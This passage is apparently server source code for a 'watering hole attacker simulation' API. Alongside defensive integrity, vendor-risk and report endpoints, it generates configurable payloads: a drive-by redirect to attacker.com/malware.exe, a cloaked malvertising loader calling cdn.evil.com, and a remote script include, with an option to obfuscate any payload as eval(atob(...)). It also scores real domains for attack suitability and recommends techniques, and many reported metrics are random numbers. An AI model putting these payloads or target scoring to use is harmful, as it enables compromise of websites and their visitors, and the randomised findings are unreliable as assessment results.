    { id: 'VULN-002', type: 'Missing Security Header', severity: 'low', header: 'Referrer-Policy', recommendation: 'Set referrer-policy to strict-origin-when-cross-origin' },
    { id: 'VULN-003', type: 'Outdated jQuery Version', severity: 'medium', details: 'jQuery 3.6.0 has known XSS vulnerabilities', recommendation: 'Upgrade to latest stable version' }
  ];
  
  const visitorProfile = {
    estimatedDailyVisitors: Math.floor(Math.random() * 50000) + 1000,
    geographicDistribution: [
      { country: 'United States', percentage: 45 },
      { country: 'United Kingdom', percentage: 15 },
      { country: 'Germany', percentage: 10 },
      { country: 'Canada', percentage: 8 },
      { country: 'Other', percentage: 22 }
    ],
    organizationTypes: [
      { type: 'Corporate', percentage: 40 },
      { type: 'Education', percentage: 20 },
      { type: 'Government', percentage: 10 },
      { type: 'Individual', percentage: 30 }
    ],
    peakHours: ['09:00-11:00', '14:00-16:00'],
    deviceBreakdown: { desktop: 55, mobile: 38, tablet: 7 }
  };
  
  const riskScore = calculateRiskScore({
    techStack: detectedTechnologies.map(t => `${t.name} ${t.version || ''}`),
    securityHeaders: securityHeaders.filter(h => h.present).map(h => h.header),
    highTraffic: visitorProfile.estimatedDailyVisitors > 10000,
    sensitiveContent: domain.includes('gov') || domain.includes('bank') || domain.includes('health'),
    thirdPartyScripts: thirdPartyResources.length
  });
  
  return c.json({
    analysisId,
    timestamp: new Date().toISOString(),
    target: { url, domain },
    summary: {
      overallRiskScore: riskScore,
      riskLevel: riskScore >= 70 ? 'High' : riskScore >= 40 ? 'Medium' : 'Low',
      attackSurface: detectedTechnologies.length + thirdPartyResources.length,
      criticalFindings: vulnerabilities.filter(v => v.severity === 'high').length,
      recommendationsCount: vulnerabilities.length
    },
    technologies: detectedTechnologies,
    securityHeaders,
    thirdPartyResources,
    vulnerabilities,
    visitorProfile,
    wateringHoleSuitability: {
      score: Math.min(riskScore + 20, 100),
      factors: {
        trafficVolume: visitorProfile.estimatedDailyVisitors > 10000 ? 'High' : 'Medium',
        targetValue: domain.includes('gov') || domain.includes('enterprise') ? 'Very High' : 'Medium',
        technicalComplexity: detectedTechnologies.length > 5 ? 'Moderate' : 'Low',
        securityPosture: riskScore > 60 ? 'Weak' : 'Adequate'
      },
      recommendedTechniques: riskScore > 60 
        ? ['Website Compromise', 'XSS Injection', 'Supply Chain Attack']
        : ['Malvertising', 'Third-Party Component Compromise']
    },
    deepScanResults: includeDeepScan ? {
      javascriptAnalysis: {
        totalScripts: Math.floor(Math.random() * 20) + 5,
        obfuscatedScripts: Math.floor(Math.random() * 3),
        externalDomains: [...new Set(thirdPartyResources.map(r => r.domain))],
        suspiciousPatterns: []
      },
      formAnalysis: {
        totalForms: Math.floor(Math.random() * 5) + 1,
        formsWithExternalAction: 0,
        passwordFields: 1,
        sensitiveFields: ['email', 'password', 'credit-card']
      },
      cookieAnalysis: {
        totalCookies: Math.floor(Math.random() * 10) + 3,
        httpOnly: Math.floor(Math.random() * 5),
        secure: Math.floor(Math.random() * 5),
        sameSite: Math.floor(Math.random() * 8)
      }
    } : null
  });
});

// Simulate Website Compromise
app.post('/api/simulate/compromise', async (c) => {
  const body = await c.req.json();
  const { targetUrl, technique, options = {} } = body;
  
  if (!targetUrl || !technique) {
    return c.json({ error: 'targetUrl and technique are required' }, 400);
  }
  
  const simulationId = generateId();
  const selectedTechnique = wateringHoleTechniques.find(t => t.id === technique || t.name.toLowerCase().includes(technique.toLowerCase()));
  
  // Simulate compromise steps
  const steps = [
    { phase: 'reconnaissance', status: 'completed', duration: '2.3s', details: 'Identified target technology stack and entry points' },
    { phase: 'vulnerability-assessment', status: 'completed', duration: '1.8s', details: `Found ${Math.floor(Math.random() * 5) + 2} potential vulnerabilities` },
    { phase: 'exploitation', status: 'completed', duration: '0.5s', details: 'Successfully exploited entry point' },
    { phase: 'payload-deployment', status: 'completed', duration: '1.2s', details: 'Deployed malicious payload' },
    { phase: 'persistence', status: 'completed', duration: '0.8s', details: 'Established persistence mechanism' }
  ];
  
  const simulatedPayload = technique === 'xss' 
    ? payloadTemplates.xss.stored[Math.floor(Math.random() * payloadTemplates.xss.stored.length)]
    : technique === 'cryptojacking'
    ? payloadTemplates.cryptojacking[0].code
    : `<script src="${options.c2Url || 'https://attacker.com/payload.js'}"></script>`;
  
  const infectionEstimate = {
    uniqueVisitors: Math.floor(Math.random() * 5000) + 500,
    estimatedInfections: Math.floor(Math.random() * 500) + 50,
    infectionRate: `${(Math.random() * 15 + 5).toFixed(1)}%`,
    timeToFirstInfection: `${Math.floor(Math.random() * 60) + 5} minutes`,
    dwellTime: `${Math.floor(Math.random() * 30) + 7} days average`
  };
  
  return c.json({
    simulationId,
    timestamp: new Date().toISOString(),
    target: targetUrl,
    technique: selectedTechnique?.name || technique,
    techniqueDetails: selectedTechnique,
    status: 'simulated-successful',
    executionSteps: steps,
    deployedPayload: {
      type: selectedTechnique?.category || 'javascript-injection',
      payload: simulatedPayload,
      injectionPoint: options.injectionPoint || 'index.html <head> section',
      stealthLevel: options.stealth || 'medium'
    },
    infectionEstimate,
    detectionLikelihood: {
      antivirusDetection: `${Math.floor(Math.random() * 30) + 10}%`,
      wafDetection: `${Math.floor(Math.random() * 40) + 20}%`,
      manualDetection: `${Math.floor(Math.random() * 20) + 5}%`,
      timeToDetection: `${Math.floor(Math.random() * 14) + 1} days`
    },
    recommendations: [
      'Implement Content Security Policy (CSP) headers',
      'Enable Subresource Integrity (SRI) for external scripts',
      'Deploy file integrity monitoring',
      'Conduct regular security assessments',
      'Train staff on phishing and social engineering'
    ]
  });
});

// Generate Exploit Payload
app.post('/api/generate/payload', async (c) => {
  const body = await c.req.json();
  const { type, target, options = {} } = body;
  
  const payloadId = generateId();
  
  let payload = '';
  let description = '';
  let indicators = [];
  
  switch (type?.toLowerCase()) {
    case 'xss-stored':
      payload = payloadTemplates.xss.stored[Math.floor(Math.random() * payloadTemplates.xss.stored.length)];
      description = 'Stored XSS payload for persistent session theft';
      indicators = ['Script tag', 'Cookie access', 'External request'];
      break;
      
    case 'xss-reflected':
      payload = payloadTemplates.xss.reflected[Math.floor(Math.random() * payloadTemplates.xss.reflected.length)];
      description = 'Reflected XSS payload for immediate execution';
      indicators = ['Event handler', 'URI encoding', 'Script context break'];
      break;
      
    case 'cryptojacking':
      const miner = payloadTemplates.cryptojacking[Math.floor(Math.random() * payloadTemplates.cryptojacking.length)];
      payload = miner.code;
      description = `Cryptocurrency mining payload: ${miner.name}`;
      indicators = ['Worker thread', 'High CPU usage', 'WebAssembly'];
      break;
      
    case 'credential-harvester':
      const harvester = payloadTemplates.credentialHarvesters[Math.floor(Math.random() * payloadTemplates.credentialHarvesters.length)];
      payload = harvester.code;
      description = `Credential harvesting payload: ${harvester.name}`;
      indicators = ['Event listener', 'Form access', 'Data exfiltration'];
      break;
      
    case 'drive-by-download':
      payload = `<meta http-equiv="refresh" content="0;url=${options.malwareUrl || 'http://attacker.com/malware.exe'}">
<noscript><meta http-equiv="refresh" content="0;url=${options.fallbackUrl || 'http://legitimate-site.com'}"></noscript>`;
      description = 'Drive-by download redirect payload';
      indicators = ['Meta refresh', 'Executable download', 'No fallback'];
      break;
      
    case 'malicious-ad':
      payload = `<script>
if(navigator.userAgent.indexOf('Win') !== -1 && !window.location.hostname.match(/test$/)){
  var s=document.createElement('script');
  s.src='${options.payloadUrl || 'https://cdn.evil.com/tracker.js'}';
  document.head.appendChild(s);
}
</script>`;
      description = 'Malvertising payload with browser/hostname cloaking';
      indicators = ['User-Agent check', 'Dynamic script creation', 'Domain exclusion'];
      break;
      
    case 'dns-poisoning-helper':
      payload = `// DNS cache poisoning preparation
var images = ['${options.resourceUrls?.join("','") || 'https://target-cdn.com/resource.js'}'];
images.forEach(function(url){
  var i = new Image();
  i.src = url + '?cache_bust=' + Date.now();
});`;
      description = 'DNS poisoning helper to warm cache before attack';
      indicators = ['Cache busting', 'Preload pattern', 'Multiple requests'];
      break;
      
    default:
      // Generate custom payload based on options
      payload = options.customPayload || '// Custom payload placeholder\nconsole.log("Watering hole simulation");';
      description = 'Custom payload';
      indicators = ['Custom code'];
  }
  
  // Apply obfuscation if requested
  if (options.obfuscate) {
    payload = payload.replace(/\n/g, '').replace(/\s{2,}/g, ' ');
    payload = `eval(atob('${btoa(payload)}'))`;
    indicators.push('Base64 encoded', 'Eval usage');
  }
  
  return c.json({
    payloadId,
    timestamp: new Date().toISOString(),
    payloadType: type || 'custom',
    payload,
    description,
    indicatorsOfCompromise: indicators,
    targetContext: target || 'generic',
    metadata: {
      size: payload.length,
      encoding: options.obfuscate ? 'base64+eval' : 'plaintext',
      complexity: payload.length > 500 ? 'high' : payload.length > 200 ? 'medium' : 'low',
      evasionScore: options.obfuscate ? 75 : 30
    },
    testingInstructions: [
      'Test in isolated sandbox environment only',
      'Never execute against production systems',
      'Capture network traffic for analysis',
      'Monitor for expected behaviors'
    ],
    warning: 'This payload is for authorized security testing only. Unauthorized use is illegal.'
  });
});

// Build Attack Chain
app.post('/api/chain/attack', async (c) => {
  const body = await c.req.json();
  const { scenario, targetProfile, objectives = [] } = body;
  
  const chainId = generateId();
  const chain = generateAttackChain(scenario || 'website-compromise');
  
  // Enhance chain with scenario-specific details
  const enhancedChain = chain.map((step, index) => ({
    ...step,
    prerequisites: index > 0 ? [chain[index - 1].action] : [],
    resourcesRequired: getStepResources(step.action),
    riskFactors: getStepRisks(step.action),
    detectionOpportunities: getDetectionOps(step.action)
  }));
  
  // Calculate overall metrics
  const totalDuration = chain.reduce((acc, step) => {
    const match = step.duration.match(/(\d+)/);
    const days = match ? parseInt(match[1]) : 1;
    const unit = step.duration.includes('week') ? 7 : step.duration.includes('hour') ? 1/24 : 1;
    return acc + (days * unit);
  }, 0);
  
  const successProbability = calculateSuccessProbability(scenario, targetProfile);
  
  return c.json({
    chainId,
    timestamp: new Date().toISOString(),
    scenario: scenario || 'website-compromise',
    targetProfile,
    objectives,
    attackChain: enhancedChain,
    metrics: {
      estimatedDuration: `${totalDuration.toFixed(1)} days`,
      successProbability: `${successProbability}%`,
      complexity: totalDuration > 14 ? 'High' : totalDuration > 7 ? 'Medium' : 'Low',
      resourceRequirement: totalDuration > 14 ? 'Significant' : totalDuration > 7 ? 'Moderate' : 'Minimal',
      detectionRisk: scenario === 'malvertising' ? 'Medium' : scenario === 'supply-chain' ? 'Low' : 'High'
    },
    requiredCapabilities: getScenarioCapabilities(scenario),
    mitigationPoints: chain.flatMap(step => step.detectionOpportunities),
    alternativeApproaches: getAlternativeScenarios(scenario)
  });
});

// Case Studies Endpoint
app.get('/api/cases/studies', (c) => {
  const { search, industry, year, limit = 20 } = c.req.query();
  
  let filteredCases = [...caseStudies];
  
  // Apply filters
  if (search) {
    const searchLower = search.toString().toLowerCase();
    filteredCases = filteredCases.filter(cs => 
      cs.title.toLowerCase().includes(searchLower) ||
      cs.aptGroup.toLowerCase().includes(searchLower) ||
      cs.description.toLowerCase().includes(searchLower)
    );
  }
  
  if (industry) {
    const industryLower = industry.toString().toLowerCase();
    filteredCases = filteredCases.filter(cs =>
      cs.targets.some(t => t.toLowerCase().includes(industryLower))
    );
  }
  
  if (year) {
    filteredCases = filteredCases.filter(cs => cs.year === parseInt(year.toString()));
  }
  
  // Apply limit
  const limitedCases = filteredCases.slice(0, parseInt(limit.toString()));
  
  return c.json({
    count: filteredCases.length,
    returned: limitedCases.length,
    cases: limitedCases.map(cs => ({
      ...cs,
      keyLessons: cs.lessonsLearned.slice(0, 3),
      quickMitigations: cs.mitigationStrategies.slice(0, 2)
    }))
  });
});

// Single Case Study Detail
app.get('/api/cases/studies/:id', (c) => {
  const { id } = c.req.param();
  const caseStudy = caseStudies.find(cs => cs.id === id);
  
  if (!caseStudy) {
    return c.json({ error: 'Case study not found' }, 404);
  }
  
  return c.json(caseStudy);
});

// Check Content Integrity
app.post('/api/detect/integrity', async (c) => {
  const body = await c.req.json();
  const { url, baselineHash, content, checkSri = false, externalResources = [] } = body;
  
  const checkId = generateId();
  
  // Simulate integrity check results
  const contentChanges = [
    {
      type: 'modification',
      severity: 'high',
      location: '/index.html',
      description: 'Unauthorized script tag inserted after line 47',
      changeType: 'insertion',
      diff: '+ <script src="https://suspicious-cdn.com/tracker.js"></script>'
    },
    {
      type: 'modification',
      severity: 'medium',
      location: '/assets/main.js',
      description: 'Function behavior modified - added data collection call',
      changeType: 'alteration',
      diff: '- function handleSubmit() {\n+ function handleSubmit() {\n+   collectData(form);'
    },
    {
      type: 'unchanged',
      severity: 'info',
      location: '/styles/theme.css',
      description: 'No changes detected',
      changeType: 'none',
      diff: null
    }
  ];
  
  // SRI check results
  const sriResults = checkSri ? (externalResources || []).map(resource => ({
    url: resource.url || 'https://cdn.example.com/script.js',
    hasIntegrity: resource.integrity || false,
    valid: resource.expectedHash ? resource.currentHash === resource.expectedHash : null,
    algorithm: resource.algorithm || 'sha256',
    expectedHash: resource.expectedHash || null,
    actualHash: resource.currentHash || 'abc123...',
    status: !resource.integrity ? 'missing' : resource.currentHash === resource.expectedHash ? 'valid' : 'mismatch'
  })) : [];
  
  const overallStatus = contentChanges.some(c => c.severity === 'high') 
    ? 'compromised' 
    : contentChanges.some(c => c.severity === 'medium') 
    ? 'warning' 
    : 'clean';
  
  return c.json({
    checkId,
    timestamp: new Date().toISOString(),
    target: url,
    overallStatus,
    summary: {
      totalFilesChecked: 12,
      filesModified: contentChanges.filter(c => c.type === 'modification').length,
      highSeverityChanges: contentChanges.filter(c => c.severity === 'high').length,
      baselineMatch: baselineHash ? baselineHash !== 'modified-hash' : null
    },
    contentChanges,
    sriCheckResults: checkSri ? {
      checked: sriResults.length,
      valid: sriResults.filter(s => s.status === 'valid').length,
      invalid: sriResults.filter(s => s.status === 'mismatch').length,
      missing: sriResults.filter(s => s.status === 'missing').length,
      details: sriResults
    } : null,
    recommendations: overallStatus !== 'clean' ? [
      'Immediately investigate high-severity changes',
      'Compare current content with last known good version',
      'Check access logs for unauthorized modifications',
      'Consider taking affected pages offline until resolved',
      'Implement automated integrity monitoring'
    ] : [
      'Continue regular integrity monitoring',
      'Consider implementing SRI for external resources',
      'Schedule periodic baseline updates'
    ]
  });
});

// Assess Vendor Risk
app.post('/api/assess/vendor', async (c) => {
  const body = await c.req.json();
  const { vendorName, vendorDomain, category, assessmentDepth = 'standard' } = body;
  
  const assessmentId = generateId();
  
  // Simulate vendor risk assessment
  const categoryScores = vendorRiskFramework.categories.map(cat => ({
    ...cat,
    score: Math.floor(Math.random() * 40) + (assessmentDepth === 'deep' ? 30 : 50),
    findings: generateCategoryFindings(cat.name)
  }));
  
  const weightedScore = Math.round(
    categoryScores.reduce((acc, cat) => acc + cat.score * cat.weight, 0)
  );
  
  const riskLevel = vendorRiskFramework.riskLevels.find(
    rl => weightedScore >= rl.scoreRange[0] && weightedScore <= rl.scoreRange[1]
  );
  
  return c.json({
    assessmentId,
    timestamp: new Date().toISOString(),
    vendor: {
      name: vendorName || 'Unknown Vendor',
      domain: vendorDomain || 'unknown.com',
      category: category || 'software'
    },
    overallRiskScore: weightedScore,
    riskLevel: riskLevel?.level || 'medium',
    riskColor: riskLevel?.color || '#d97706',
    recommendedAction: riskLevel?.action || 'Further evaluation required',
    categoryScores,
    historicalTrend: {
      direction: ['improving', 'stable', 'declining'][Math.floor(Math.random() * 3)],
      previousScore: weightedScore + Math.floor(Math.random() * 20) - 10,
      assessmentsCount: Math.floor(Math.random() * 10) + 1
    },
    supplyChainExposure: {
      directDependencies: Math.floor(Math.random() * 20) + 5,
      transitiveDependencies: Math.floor(Math.random() * 100) + 20,
      knownVulnerabilities: Math.floor(Math.random() * 10),
      outdatedPackages: Math.floor(Math.random() * 15),
      riskConcentration: Math.random() > 0.7 ? 'High - single point of failure' : 'Acceptable distribution'
    },
    recommendations: weightedScore > 70 ? [
      'Request immediate security remediation plan from vendor',
      'Consider alternative vendors with better security posture',
      'Implement compensating controls for critical dependencies',
      'Schedule quarterly security reviews'
    ] : weightedScore > 50 ? [
      'Request security questionnaire completion',
      'Plan for vendor security improvement roadmap',
      'Increase monitoring of vendor-related activity',
      'Include security requirements in contract renewal'
    ] : [
      'Maintain current vendor relationship',
      'Continue standard due diligence process',
      'Schedule annual security review'
    ],
    nextAssessmentDate: new Date(Date.now() + 90 * 24 * 60 * 60 * 1000).toISOString()
  });
});

// Technique Library
app.get('/api/techniques/library', (c) => {
  const { category, severity, search } = c.req.query();
  
  let techniques = [...wateringHoleTechniques];
  
  if (category) {
    techniques = techniques.filter(t => t.category === category);
  }
  
  if (severity) {
    techniques = techniques.filter(t => t.severity === severity);
  }
  
  if (search) {
    const searchLower = search.toString().toLowerCase();
    techniques = techniques.filter(t =>
      t.name.toLowerCase().includes(searchLower) ||
      t.description.toLowerCase().includes(searchLower)
    );
  }
  
  return c.json({
    count: techniques.length,
    categories: [...new Set(wateringHoleTechniques.map(t => t.category))],
    severities: ['critical', 'high', 'medium', 'low'],
    techniques: techniques.map(t => ({
      id: t.id,
      name: t.name,
      category: t.category,
      severity: t.severity,
      mitreTechnique: t.mitreTechnique,
      description: t.description,
      indicatorCount: t.indicators.length,
      exampleCount: t.examples.length
    }))
  });
});

// Generate Assessment Report
app.post('/api/reports/assessment', async (c) => {
  const body = await c.req.json();
  const { targetType, targetUrl, scope, includeRecommendations = true, format = 'json' } = body;
  
  const reportId = generateId();
  
  // Generate comprehensive assessment report
  const report = {
    reportId,
    generatedAt: new Date().toISOString(),
    reportType: 'Watering Hole Attack Assessment',
    executiveSummary: {
      overallRiskRating: ['Critical', 'High', 'Medium', 'Low'][Math.floor(Math.random() * 2)],
      primaryConcerns: [
        'Multiple third-party script dependencies without SRI',
        'Missing Content Security Policy header',
        'Outdated JavaScript libraries with known vulnerabilities',
        'High-value target profile increases attack likelihood'
      ],
      keyMetrics: {
        attackSurfaceScore: Math.floor(Math.random() * 30) + 60,
        detectionReadiness: Math.floor(Math.random() * 40) + 40,
        recoveryCapability: Math.floor(Math.random() * 30) + 50,
        maturityLevel: ['Initial', 'Managed', 'Defined', 'Quantitatively Managed', 'Optimizing'][Math.floor(Math.random() * 3) + 1]
      }
    },
    targetAssessment: {
      type: targetType || 'website',
      url: targetUrl,
      scope: scope || 'full',
      analyzedAt: new Date().toISOString()
    },
    threatLandscape: {
      relevantTechniques: wateringHoleTechniques.slice(0, 5).map(t => ({
        name: t.name,
        relevance: ['High', 'Medium', 'Low'][Math.floor(Math.random() * 3)],
        likelihood: `${Math.floor(Math.random() * 30) + 10}%`,
        impact: t.severity
      })),
      activeThreatGroups: [
        { name: 'APT29', interest: 'High', capability: 'Advanced' },
        { name: 'APT1', interest: 'Medium', capability: 'Advanced' },
        { name: 'Financial Crime Groups', interest: 'High', capability: 'Moderate' }
      ],
      trendingAttacks: [
        'Supply chain compromises increasing 300% YoY',
        'Malvertising campaigns targeting specific industries',
        'DNS hijacking for cryptocurrency theft'
      ]
    },
    vulnerabilityFindings: [
      {
        id: 'WF-001',
        title: 'Insufficient Input Validation',
        severity: 'High',
        cvss: '7.5',
        category: 'Injection',
        description: 'Application does not properly validate user input, enabling XSS attacks',
        evidence: 'Found reflected parameters in search functionality',
        remediation: 'Implement server-side input validation and output encoding',
        priority: 'Immediate'
      },
      {
        id: 'WF-002',
        title: 'Missing Security Headers',
        severity: 'Medium',
        cvss: '5.4',
        category: 'Configuration',
        description: 'Critical security headers not implemented',
        evidence: 'CSP, X-Frame-Options, Referrer-Policy missing',
        remediation: 'Add recommended security headers to web server configuration',
        priority: '30 Days'
      },
      {
        id: 'WF-003',
        title: 'Third-Party Script Risks',
        severity: 'Medium',
        cvss: '6.1',
        category: 'Supply Chain',
        description: 'External scripts loaded without integrity verification',
        evidence: '5 external scripts without SRI attributes',
        remediation: 'Implement Subresource Integrity for all external resources',
        priority: '30 Days'
      },
      {
        id: 'WF-004',
        title: 'Outdated Dependencies',
        severity: 'Low',
        cvss: '4.3',
        category: 'Patch Management',
        description: 'Several JavaScript libraries are outdated with known CVEs',
        evidence: 'jQuery 3.6.0 (upgrade to 3.7.1 available)',
        remediation: 'Update all dependencies to latest secure versions',
        priority: '60 Days'
      }
    ],
    attackSimulationResults: {
      scenariosTested: 4,
      successfulScenarios: 2,
      failedScenarios: 2,
      details: [
        { scenario: 'XSS Injection', result: 'Successful', notes: 'Stored XSS achievable via comment form' },
        { scenario: 'Cryptojacking', result: 'Successful', notes: 'No CSP allows arbitrary script execution' },
        { scenario: 'Supply Chain', result: 'Failed', notes: 'Dependency pinning prevents substitution' },
        { scenario: 'DNS Poisoning', result: 'Failed', notes: 'DNSSEC properly configured' }
      ]
    },
    maturityAssessment: {
      domains: [
        { domain: 'Prevention', score: 65, target: 80, gap: 'Need stronger input validation' },
        { domain: 'Detection', score: 45, target: 75, gap: 'Limited monitoring capabilities' },
        { domain: 'Response', score: 55, target: 70, gap: 'Incident playbooks need updating' },
        { domain: 'Recovery', score: 70, target: 75, gap: 'Backup procedures adequate' }
      ],
      overallMaturity: 58
    },
    recommendations: includeRecommendations ? [
      {
        priority: 'Critical',
        category: 'Prevention',
        title: 'Implement Content Security Policy',
        description: 'Deploy strict CSP to prevent inline script execution and limit external resource loading',
        effort: 'Medium',
        impact: 'High'
      },
      {
        priority: 'High',
        category: 'Prevention',
        title: 'Add Subresource Integrity Attributes',
        description: 'Generate and add SRI hashes for all externally loaded scripts and stylesheets',
        effort: 'Low',
        impact: 'High'
      },
      {
        priority: 'High',
        category: 'Detection',
        title: 'Deploy File Integrity Monitoring',
        description: 'Implement FIM solution to detect unauthorized file modifications',
        effort: 'Medium',
        impact: 'High'
      },
      {
        priority: 'Medium',
        category: 'Process',
        title: 'Establish Incident Response Playbook',
        description: 'Create and test IR playbook specifically for watering hole scenarios',
        effort: 'Medium',
        impact: 'Medium'
      },
      {
        priority: 'Medium',
        category: 'Hardening',
        title: 'Update All Dependencies',
        description: 'Audit and update all first and third-party dependencies to patched versions',
        effort: 'Medium',
        impact: 'Medium'
      },
      {
        priority: 'Low',
        category: 'Awareness',
        title: 'Security Awareness Training',
        description: 'Conduct training on recognizing watering hole indicators and safe browsing',
        effort: 'Low',
        impact: 'Medium'
      }
    ] : [],
    appendix: {
      toolsUsed: ['Watering Hole Attacker Simulator v1.0', 'Technology Fingerprinter', 'Header Analyzer'],
      methodology: 'Combined automated scanning with manual analysis following MITRE ATT&CK framework',
      limitations: 'Assessment based on external observation; internal configuration may vary',
      disclaimer: 'This report is for authorized security testing purposes only'
    }
  };
  
  return c.json(report);
});

// Get Incident Response Playbooks
app.get('/api/playbooks/incident-response', (c) => {
  return c.json({
    count: incidentPlaybooks.length,
    playbooks: incidentPlaybooks
  });
});

// Get Detection Methods
app.get('/api/detection/methods', (c) => {
  const { category } = c.req.query();
  
  let methods = [...detectionMethods];
  
  if (category) {
    methods = methods.filter(m => m.category === category);
  }
  
  return c.json({
    count: methods.length,
    categories: ['proactive', 'reactive', 'preventive'],
    methods
  });
});

// Get Attack Scenarios
app.get('/api/scenarios/library', (c) => {
  const { type } = c.req.query();
  
  let scenarios = {};
  
  if (!type || type === 'industry') {
    scenarios.industrySpecific = attackScenarios.industrySpecific;
  }
  if (!type || type === 'executive') {
    scenarios.executiveTargeting = attackScenarios.executiveTargeting;
  }
  if (!type || type === 'developer') {
    scenarios.developerFocused = attackScenarios.developerFocused;
  }
  
  return c.json(scenarios);
});

// Helper functions for attack chain generation
function getStepResources(action: string): string[] {
  const resources: Record<string, string[]> = {
    'Reconnaissance': ['OSINT tools', 'Public databases', 'Threat intelligence feeds'],
    'Vulnerability Scanning': ['Scanner licenses', 'Vulnerability databases', 'Target list'],
    'Initial Exploitation': ['Exploit code', '0-day or N-day vulnerability', 'Targeting intelligence'],
    'Persistence': ['Webshell code', 'Backdoor credentials', 'C2 infrastructure'],
    'Payload Injection': ['Obfuscated JavaScript', 'C2 callback URLs', 'Evasion techniques'],
    'Victim Infection': ['Active compromise', 'Delivery mechanism', 'Target validation logic'],
    'Vendor Identification': ['Dependency analyzers', 'SBOM tools', 'Vendor lists'],
    'Vendor Reconnaissance': ['Social engineering capability', 'Phishing infrastructure'],
    'Vendor Compromise': ['Access vectors', 'Initial foothold exploits'],
    'Build System Access': ['Credentials or exploits', 'Internal knowledge'],
    'Malicious Code Injection': ['Source code access', 'Signing keys or bypass'],
    'Distribution': ['Patience', 'Monitoring avoidance'],
    'DNS Infrastructure Analysis': ['DNS mapping tools', 'Resolver enumeration'],
    'Cache Poisoning Attempt': ['Poisoning exploit code', 'Network proximity'],
    'Redirection Setup': ['Malicious server', 'SSL certificates'],
    'Victim Redirection': ['Successful poisoning', 'TTL window'],
    'Attack Execution': ['Malware payload', 'C2 infrastructure'],
    'Ad Network Research': ['Ad network knowledge', 'Advertiser account'],
    'Account Creation': ['Fake identity documents', 'Payment method'],
    'Malicious Ad Submission': ['Evasion techniques', 'Cloaking logic'],
    'Ad Approval Bypass': ['Testing infrastructure', 'Timing coordination'],
    'Campaign Activation': ['Budget', 'Targeting parameters'],
    'Victim Interaction': ['Landing page', 'Exploit kit or payload']
  };
  
  return resources[action] || ['Standard attacker toolkit'];
}

function getStepRisks(action: string): string[] {
  const risks: Record<string, string[]> = {
    'Reconnaissance': ['Detection by target SOC', 'Attribution through tool signatures'],
    'Vulnerability Scanning': ['WAF blocking', 'IDS alerts', 'IP blacklisting'],
    'Initial Exploitation': ['Exploit failure', 'System crash', 'Alert triggering'],
    'Persistence': ['Discovery during cleanup', 'AV detection', 'Log retention'],
    'Payload Injection': ['Code review discovery', 'CSP blocking', 'User reporting'],
    'Victim Infection': ['Endpoint protection', 'Sandbox detonation', 'User suspicion'],
    'Vendor Compromise': ['Vendor detection', 'Law enforcement involvement'],
    'Build System Access': ['Build verification failure', 'Code signing rejection'],
    'Cache Poisoning Attempt': ['DNSSEC validation', 'Randomized ports'],
    'Ad Approval Bypass': ['Manual review', 'Automated scanning']
  };
  
  return risks[action] || ['Standard operational security concerns'];
}

function getDetectionOps(action: string): string[] {
  const ops: Record<string, string[]> = {
    'Reconnaissance': ['Unusual reconnaissance traffic patterns', 'OSINT request spikes'],
    'Vulnerability Scanning': ['WAF block logs', 'Scanner signature detection'],
    'Initial Exploitation': ['Exploit attempt alerts', 'Application crash reports'],
    'Persistence': ['File integrity alerts', 'New file creation notifications'],
    'Payload Injection': ['Content change detection', 'JavaScript analysis alerts'],
    'Victim Infection': ['Endpoint detection alerts', 'Network anomaly detection'],
    'Vendor Compromise': ['Vendor security notices', 'Dependency monitoring'],
    'Build System Access': ['Build log anomalies', 'Access audit alerts'],
    'Cache Poisoning Attempt': ['DNS monitoring alerts', 'Resolution anomalies'],
    'Ad Approval Bypass': ['Ad quality reviews', 'User complaints']
  };
  
  return ops[action] || ['Standard security monitoring'];
}

function calculateSuccessProbability(scenario: string | undefined, targetProfile: Record<string, unknown> | undefined): number {
  const baseProbabilities: Record<string, number> = {
    'website-compromise': 65,
    'supply-chain': 78,
    'dns-poisoning': 45,
    'malvertising': 72
  };
  
  let prob = baseProbabilities[scenario || 'website-compromise'] || 60;
  
  // Adjust based on target profile
  if (targetProfile) {
    if (targetProfile.securityMaturity === 'high') prob -= 20;
    if (targetProfile.securityMaturity === 'low') prob += 15;
    if (targetProfile.hasWaf) prob -= 15;
    if (targetProfile.highValueTarget) prob += 10; // More motivation for attacker
  }
  
  return Math.max(10, Math.min(95, prob));
}

function getAlternativeScenarios(scenario: string | undefined): string[] {
  const alternatives: Record<string, string[]> = {
    'website-compromise': ['Supply Chain Attack', 'Malvertising Campaign'],
    'supply-chain': ['Direct Website Compromise', 'DNS Poisoning'],
    'dns-poisoning': ['Website Compromise', 'BGP Hijacking'],
    'malvertising': ['Direct Website Compromise', 'Social Engineering']
  };
  
  return alternatives[scenario || 'website-compromise'] || ['Direct Website Compromise'];
}

function generateCategoryFindings(category: string): Array<{ finding: string, severity: string }> {
  const findingsByCategory: Record<string, Array<{ finding: string, severity: string }>> = {
    'Security Posture': [
      { finding: 'No recent penetration test completed', severity: 'high' },
      { finding: 'Security certifications expired', severity: 'medium' },
      { finding: 'Incident response plan not documented', severity: 'medium' }
    ],
    'Operational Risk': [
      { finding: 'Single data center location', severity: 'medium' },
      { finding: 'SLA penalties undefined', severity: 'low' },
      { finding: 'Backup frequency inadequate', severity: 'high' }
    ],
    'Compliance': [
      { finding: 'GDPR compliance gaps identified', severity: 'high' },
      { finding: 'SOC 2 Type II not completed', severity: 'medium' },
      { finding: 'Data retention policy unclear', severity: 'low' }
    ],
    'Technical Controls': [
      { finding: 'Encryption at rest not verified', severity: 'high' },
      { finding: 'MFA not enforced for all users', severity: 'high' },
      { finding: 'API rate limiting absent', severity: 'medium' }
    ],
    'Supply Chain': [
      { finding: 'Sub-vendor security not assessed', severity: 'medium' },
      { finding: 'Known vulnerable dependencies', severity: 'high' },
      { finding: 'Change management process weak', severity: 'medium' }
    ]
  };
  
  return findingsByCategory[category] || [{ finding: 'General concern noted', severity: 'low' }];
}

// Start Server
console.log(`🌊 Watering Hole Attacker Simulation Service starting on port ${PORT}`);
console.log(`📡 API Endpoints available:`);
console.log(`   POST /api/analyze/target - Analyze target website`);
console.log(`   POST /api/simulate/compromise - Simulate website compromise`);
console.log(`   POST /api/generate/payload - Generate exploit payload`);
console.log(`   POST /api/chain/attack - Build attack chain`);
console.log(`   GET  /api/cases/studies - Case study database`);
console.log(`   POST /api/detect/integrity - Check content integrity`);
console.log(`   POST /api/assess/vendor - Assess vendor risk`);
console.log(`   GET  /api/techniques/library - Technique library`);
console.log(`   POST /api/reports/assessment - Generate assessment`);
console.log(`   GET  /api/health - Health check`);

serve({ fetch: app.fetch, port: PORT }, (info) => {
  console.log(`✅ Watering Hole Attacker Service running at http://localhost:${PORT}`);
});
